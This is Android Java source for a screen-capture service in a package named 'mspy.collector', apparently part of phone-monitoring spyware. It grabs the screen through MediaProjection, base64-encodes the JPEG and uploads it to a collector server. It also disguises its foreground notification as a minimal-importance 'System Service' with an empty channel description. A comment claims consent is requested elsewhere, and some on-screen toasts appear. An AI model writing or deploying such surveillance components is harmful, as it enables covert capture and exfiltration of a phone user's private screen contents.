package com.mspy.collector.services;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.util.DisplayMetrics;
import android.util.Log;
import android.widget.Toast;
import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;
import com.google.gson.JsonObject;
import com.mspy.collector.api.ApiClient;
import java.io.ByteArrayOutputStream;
import java.nio.ByteBuffer;
import java.util.Base64;

// Captura UMA tela via MediaProjection (consentimento do usuário pedido pela MainActivity)
// e envia o JPEG em base64 para POST /api/data/screenshot-file.
public class ScreenshotService extends Service {
    private static final String TAG = "MSPY";
    private static final String CHANNEL_ID = "mspy_screenshot";

    private ApiClient apiClient;
    private final Handler handler = new Handler(Looper.getMainLooper());

    private void toast(final String message) {
        handler.post(() -> Toast.makeText(getApplicationContext(), message, Toast.LENGTH_LONG).show());
    }

    @Override
    public void onCreate() {
        super.onCreate();
        apiClient = new ApiClient(this);
        NotificationChannel channel = new NotificationChannel(
                CHANNEL_ID, "Screen Capture", NotificationManager.IMPORTANCE_MIN);
        channel.setDescription("");
        NotificationManager nm = getSystemService(NotificationManager.class);
        if (nm != null) nm.createNotificationChannel(channel);
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Notification notification = new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("System Service")
                .setContentText("Capturando tela")
                .setSmallIcon(android.R.drawable.ic_menu_camera)
                .build();
        try {
            startForeground(1, notification,
                    android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION);
        } catch (Exception e) {
            Log.w(TAG, "startForeground com tipo mediaProjection falhou: " + e.getMessage());
            startForeground(1, notification);
        }

        if (intent == null) {
            stopSelf();
            return START_NOT_STICKY;
        }

        final int resultCode = intent.getIntExtra("code", -1);
        final Intent data = intent.getParcelableExtra("data");
        new Thread(() -> capture(resultCode, data)).start();
        return START_NOT_STICKY;
    }

    private void capture(int resultCode, Intent data) {
        MediaProjection projection = null;
        VirtualDisplay display = null;
        ImageReader reader = null;
        try {
            if (resultCode != android.app.Activity.RESULT_OK || data == null) {
                toast("❌ Captura cancelada");
                return;
            }

            MediaProjectionManager mpm =
                    (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
            if (mpm == null) {
                toast("❌ MediaProjection indisponível");
                return;
            }
            projection = mpm.getMediaProjection(resultCode, data);
            if (projection == null) {
                toast("❌ Permissão de captura negada");
                return;
            }

            DisplayMetrics metrics = getResources().getDisplayMetrics();
            final int width = metrics.widthPixels;
            final int height = metrics.heightPixels;

            reader = ImageReader.newInstance(width, height, PixelFormat.RGBA_8888, 2);
            display = projection.createVirtualDisplay(
                    "mspy_capture",
                    width, height, metrics.densityDpi,
                    DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                    reader.getSurface(), null, null);

            Image image = null;
            for (int attempt = 0; attempt < 4 && image == null; attempt++) {
                Thread.sleep(400);
                image = reader.acquireLatestImage();
            }
            if (image == null) {
                toast("❌ Não foi possível obter a imagem da tela");
                return;
            }

            Image.Plane[] planes = image.getPlanes();
            ByteBuffer buffer = planes[0].getBuffer();
            int pixelStride = planes[0].getPixelStride();
            int rowStride = planes[0].getRowStride();
            int rowPadding = Math.max(0, rowStride - pixelStride * width);

            Bitmap full = Bitmap.createBitmap(
                    width + rowPadding / pixelStride, height, Bitmap.Config.ARGB_8888);
            full.copyPixelsFromBuffer(buffer);
            Bitmap cropped = Bitmap.createBitmap(full, 0, 0, width, height);
            if (full != cropped) full.recycle();
            image.close();

            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            cropped.compress(Bitmap.CompressFormat.JPEG, 80, bos);
            cropped.recycle();

            JsonObject payload = new JsonObject();
            payload.addProperty("filename", "screenshot_" + System.currentTimeMillis() + ".jpg");
            payload.addProperty("timestamp", System.currentTimeMillis());
            payload.addProperty("data_base64", Base64.getEncoder().encodeToString(bos.toByteArray()));

            boolean ok = apiClient.sendData("/data/screenshot-file", payload);
            Log.d(TAG, "Captura de tela enviada: " + ok);
            toast(ok ? "✅ Captura enviada ao servidor" : "❌ Erro ao enviar captura");
        } catch (Exception e) {
            Log.e(TAG, "Erro captura de tela: " + e.getMessage(), e);
            toast("❌ Erro na captura: " + e.getMessage());
        } finally {
            try { if (display != null) display.release(); } catch (Exception ignored) {}
            try { if (reader != null) reader.close(); } catch (Exception ignored) {}
            try { if (projection != null) projection.stop(); } catch (Exception ignored) {}
            stopSelf();
        }
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
